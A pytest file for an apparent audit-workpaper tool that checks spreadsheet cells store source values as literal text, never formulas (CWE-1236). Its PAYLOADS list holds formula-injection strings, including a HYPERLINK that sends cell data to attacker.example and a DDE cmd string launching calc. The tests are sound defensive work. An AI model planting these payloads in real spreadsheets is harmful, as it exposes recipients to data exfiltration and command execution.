"""Workpaper cells must never turn source data into spreadsheet formulas (CWE-1236)."""

from __future__ import annotations

from pathlib import Path

import openpyxl
import pytest
from openpyxl import Workbook

from itgc.workpaper.excel import Sheet, is_formula_like

PAYLOADS = [
    '=HYPERLINK("https://attacker.example/?d="&A1,"Click")',
    "=cmd|' /C calc'!A0",
    "+SUM(1,2)",
    "-2+3",
    "@SUM(A1:A2)",
    "\t=1+1",
]


@pytest.mark.parametrize("payload", PAYLOADS)
def test_formula_like_text_is_stored_as_literal_text(tmp_path: Path, payload: str) -> None:
    wb = Workbook()
    sh = Sheet(wb.active, "T.1", [("Entity", "Test")], False, "Test")
    sh.table(["Source value"], [[payload]])
    path = tmp_path / "wp.xlsx"
    wb.save(path)

    ws = openpyxl.load_workbook(path).active
    cell = next(c for row in ws.iter_rows() for c in row if c.value == payload)
    assert cell.data_type == "s" and cell.quotePrefix  # text, never a formula
    raw = openpyxl.load_workbook(path, data_only=False).active
    assert not any(c.data_type == "f" for row in raw.iter_rows() for c in row)


def test_ordinary_values_are_unchanged() -> None:
    assert not any(is_formula_like(v) for v in ["alice", "a=b", "2026-01-01", 5, None, -3])
    assert all(is_formula_like(v) for v in PAYLOADS)


def test_demo_workpapers_contain_no_formulas(demo_run: object) -> None:
    from itgc.engine.runner import RunResult
    assert isinstance(demo_run, RunResult)
    for path in demo_run.outputs.values():
        if path.suffix == ".xlsx":
            wb = openpyxl.load_workbook(path)
            assert not any(c.data_type == "f" for ws in wb for row in ws.iter_rows()
                           for c in row), path.name
